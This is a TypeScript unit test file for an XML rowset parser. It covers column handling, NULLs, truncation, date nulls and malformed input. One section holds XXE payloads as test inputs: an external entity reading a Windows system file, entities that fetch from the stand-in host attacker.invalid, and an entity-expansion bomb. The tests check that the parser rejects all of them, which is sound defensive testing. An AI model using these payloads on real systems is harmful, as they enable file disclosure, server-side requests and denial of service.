import { describe, expect, it } from "vitest";
import { parseRowset } from "../../../src/core/bip/rowset";
import type { QueryResult } from "../../../src/core/bip/rowset";

function parse(xml: string, maxRows = 100): QueryResult {
  const r = parseRowset(xml, { maxRows });
  if (!r.ok) throw new Error(`expected success, got ${r.error.kind}: ${r.error.message}`);
  return r.value;
}

function failKind(xml: string, maxRows = 100): string {
  const r = parseRowset(xml, { maxRows });
  return r.ok ? "ok" : r.error.kind;
}

const rowset = (rows: string, echo = "<QUERY1>select 1 from dual</QUERY1>"): string => `<?xml version="1.0" encoding="UTF-8"?><ROWSET>${echo}${rows}</ROWSET>`;

describe("parseRowset: normal results", () => {
  it("reads columns by position and values in order", () => {
    const r = parse(rowset("<ROW><A>1</A><B>x</B></ROW><ROW><A>2</A><B>y</B></ROW>"));
    expect(r.columns).toEqual(["A", "B"]);
    expect(r.rows).toEqual([["1", "x"], ["2", "y"]]);
    expect(r.truncated).toBe(false);
  });

  it("skips the parameter echo element before the rows", () => {
    const r = parse(rowset("<ROW><A>1</A></ROW>", "<QUERY1>select &lt;&gt; ' from dual</QUERY1><OTHER><X>1</X></OTHER><EMPTY/>"));
    expect(r.columns).toEqual(["A"]);
    expect(r.rows).toEqual([["1"]]);
  });

  it("keeps duplicate column names as separate columns", () => {
    const r = parse(rowset("<ROW><A>1</A><A>2</A></ROW><ROW><A>3</A><A>4</A></ROW>"));
    expect(r.columns).toEqual(["A", "A"]);
    expect(r.rows).toEqual([["1", "2"], ["3", "4"]]);
  });

  it("treats empty and self-closing elements as NULL", () => {
    const r = parse(rowset("<ROW><A></A><B/><C>0</C></ROW>"));
    expect(r.rows).toEqual([[null, null, "0"]]);
  });

  it("decodes the predefined entities, numeric references and CDATA", () => {
    const r = parse(rowset("<ROW><A>a &amp; b &lt;c&gt; &quot;d&quot; &apos;e&apos; &#65;&#x42;</A><B><![CDATA[<raw & text>]]></B></ROW>"));
    expect(r.rows).toEqual([[`a & b <c> "d" 'e' AB`, "<raw & text>"]]);
  });

  it("keeps whitespace and the leading newline of a long text value as sent", () => {
    const r = parse(rowset("<ROW><A>\nline1\nline2 </A></ROW>"));
    expect(r.rows).toEqual([["\nline1\nline2 "]]);
  });

  it("keeps non-ASCII text and dates as text", () => {
    const r = parse(rowset("<ROW><N>caf\u00e9 \u4e2d\u6587</N><D>2026-01-01T00:00:00.000+00:00</D></ROW>"));
    expect(r.rows).toEqual([["caf\u00e9 \u4e2d\u6587", "2026-01-01T00:00:00.000+00:00"]]);
  });

  it("ignores whitespace between elements", () => {
    const r = parse("<ROWSET>\n  <QUERY1>q</QUERY1>\n  <ROW>\n    <A>1</A>\n  </ROW>\n</ROWSET>");
    expect(r.rows).toEqual([["1"]]);
  });
});

describe("parseRowset: empty results and truncation", () => {
  it("returns no rows and no columns for an empty result", () => {
    const r = parse(rowset(""));
    expect(r).toEqual({ columns: [], rows: [], truncated: false });
  });

  it("handles a self-closing ROWSET", () => {
    expect(parse("<ROWSET/>")).toEqual({ columns: [], rows: [], truncated: false });
  });

  it("is not truncated when the row count equals the limit", () => {
    const r = parse(rowset("<ROW><A>1</A></ROW><ROW><A>2</A></ROW>"), 2);
    expect(r.rows).toHaveLength(2);
    expect(r.truncated).toBe(false);
  });

  it("flags truncation and keeps only the limit when one extra row is present", () => {
    const r = parse(rowset("<ROW><A>1</A></ROW><ROW><A>2</A></ROW><ROW><A>3</A></ROW>"), 2);
    expect(r.rows).toEqual([["1"], ["2"]]);
    expect(r.truncated).toBe(true);
  });

  it("stops reading early on a large result and still reports truncation", () => {
    const rows = Array.from({ length: 50_000 }, (_, i) => `<ROW><A>${String(i)}</A><B>text</B></ROW>`).join("");
    const r = parse(rowset(rows), 100);
    expect(r.rows).toHaveLength(100);
    expect(r.truncated).toBe(true);
    expect(r.rows[99]).toEqual(["99", "text"]);
  });

  it("reads a large result in full when under the limit", () => {
    const rows = Array.from({ length: 20_000 }, (_, i) => `<ROW><A>${String(i)}</A></ROW>`).join("");
    const r = parse(rowset(rows), 100_000);
    expect(r.rows).toHaveLength(20_000);
    expect(r.truncated).toBe(false);
  });

  it("treats a limit of zero as truncated when any row exists", () => {
    expect(parse(rowset("<ROW><A>1</A></ROW>"), 0)).toEqual({ columns: ["A"], rows: [], truncated: true });
  });
});

describe("parseRowset: null dates", () => {
  const D1 = "2026-01-01T00:00:00.000+00:00";
  it("turns the literal text null into NULL in a date column", () => {
    const r = parse(rowset(`<ROW><D>${D1}</D></ROW><ROW><D>null</D></ROW>`));
    expect(r.rows).toEqual([[D1], [null]]);
  });

  it("keeps the text null in a text column", () => {
    const r = parse(rowset("<ROW><S>abc</S></ROW><ROW><S>null</S></ROW>"));
    expect(r.rows).toEqual([["abc"], ["null"]]);
  });

  it("keeps the text null when the column has nothing to prove it is a date", () => {
    expect(parse(rowset("<ROW><S>null</S></ROW>")).rows).toEqual([["null"]]);
  });

  it("only changes the date column, not a text column in the same rows", () => {
    const r = parse(rowset(`<ROW><D>${D1}</D><S>null</S></ROW><ROW><D>null</D><S>x</S></ROW>`));
    expect(r.rows).toEqual([[D1, "null"], [null, "x"]]);
  });
});

describe("parseRowset: XXE and DTD payloads are rejected, never expanded", () => {
  it("rejects an external file entity", () => {
    const xml = '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><ROWSET><ROW><A>&xxe;</A></ROW></ROWSET>';
    expect(failKind(xml)).toBe("invalid_response");
  });

  it("rejects an external HTTP entity (no network access is attempted)", () => {
    const xml = '<!DOCTYPE r [<!ENTITY xxe SYSTEM "http://attacker.invalid/x">]><ROWSET><ROW><A>&xxe;</A></ROW></ROWSET>';
    expect(failKind(xml)).toBe("invalid_response");
  });

  it("rejects a parameter entity", () => {
    const xml = '<!DOCTYPE r [<!ENTITY % p SYSTEM "http://attacker.invalid/p.dtd"> %p;]><ROWSET/>';
    expect(failKind(xml)).toBe("invalid_response");
  });

  it("rejects an entity expansion bomb", () => {
    const xml = '<!DOCTYPE lolz [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;"><!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">]><ROWSET><ROW><A>&c;</A></ROW></ROWSET>';
    expect(failKind(xml)).toBe("invalid_response");
  });

  it("rejects an internal entity declaration", () => {
    expect(failKind('<!DOCTYPE r [<!ENTITY e "value">]><ROWSET><ROW><A>&e;</A></ROW></ROWSET>')).toBe("invalid_response");
  });

  it("rejects an undeclared entity reference", () => {
    expect(failKind("<ROWSET><ROW><A>&undefined;</A></ROW></ROWSET>")).toBe("invalid_response");
  });

  it("does not leak the file path or any content in the error message", () => {
    const r = parseRowset('<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///secret/file">]><ROWSET><ROW><A>&xxe;</A></ROW></ROWSET>', { maxRows: 10 });
    expect(r.ok).toBe(false);
    if (!r.ok) expect(JSON.stringify(r.error)).not.toMatch(/secret|file:|xxe/);
  });
});

describe("parseRowset: malformed and unexpected input fails safe", () => {
  it.each([
    ["empty string", ""],
    ["plain text", "not xml"],
    ["unclosed root", "<ROWSET><ROW><A>1</A></ROW>"],
    ["mismatched tags", "<ROWSET><ROW><A>1</B></ROW></ROWSET>"],
    ["two roots", "<ROWSET/><ROWSET/>"],
    ["an invalid character", "<ROWSET><ROW><A>\u0000</A></ROW></ROWSET>"],
    ["a bare ampersand", "<ROWSET><ROW><A>a & b</A></ROW></ROWSET>"],
    ["truncated mid-element", "<ROWSET><ROW><A>1</A></ROW><ROW><A>2"],
  ])("rejects %s", (_name, xml) => {
    expect(failKind(xml)).toBe("invalid_response");
  });

  it("rejects the wrong root element", () => {
    expect(failKind("<html><body/></html>")).toBe("invalid_response");
  });

  it("rejects rows whose column counts differ", () => {
    expect(failKind(rowset("<ROW><A>1</A><B>2</B></ROW><ROW><A>3</A></ROW>"))).toBe("invalid_response");
  });

  it("rejects markup nested inside a value", () => {
    expect(failKind(rowset("<ROW><A><B>1</B></A></ROW>"))).toBe("invalid_response");
  });

  it("rejects an absurd number of columns", () => {
    const cells = Array.from({ length: 1001 }, (_, i) => `<C${String(i)}>1</C${String(i)}>`).join("");
    expect(failKind(rowset(`<ROW>${cells}</ROW>`))).toBe("invalid_response");
  });

  it("rejects an invalid limit", () => {
    expect(failKind(rowset(""), -1)).toBe("config");
    expect(failKind(rowset(""), 1.5)).toBe("config");
  });

  it("never throws on odd input", () => {
    for (const s of ["<", "<<>>", "<![CDATA[", "<ROWSET><![CDATA[x", "\u0000", "<?xml", "<!--", "</ROWSET>"]) {
      expect(() => parseRowset(s, { maxRows: 5 })).not.toThrow();
    }
  });
});
